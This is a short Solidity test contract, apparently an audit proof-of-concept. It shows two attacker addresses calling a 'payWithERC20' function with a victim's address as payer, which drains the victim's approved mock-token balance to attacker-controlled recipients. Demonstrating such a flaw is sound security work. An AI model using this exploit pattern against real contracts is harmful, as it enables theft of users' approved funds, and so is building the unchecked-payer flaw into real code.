// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_442_L04_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker1 = address(0xA11CE1);
    address internal attacker2 = address(0xA11CE2);
    address internal recipient1 = address(0xC0FFEE1);
    address internal recipient2 = address(0xC0FFEE2);

    function _setup() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker1);
        _attacker(attacker2);
        _attacker(recipient1);
        _attacker(recipient2);
        _protocol(address(blueprint));

        _setup();

        vm.prank(attacker1);
        blueprint.payWithERC20(address(mockToken), 400e18, victim, recipient1);

        vm.prank(attacker2);
        blueprint.payWithERC20(address(mockToken), 600e18, victim, recipient2);

        assertEq(mockToken.balanceOf(recipient1), 400e18, "split drain 1 failed");
        assertEq(mockToken.balanceOf(recipient2), 600e18, "split drain 2 failed");
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
    }
}
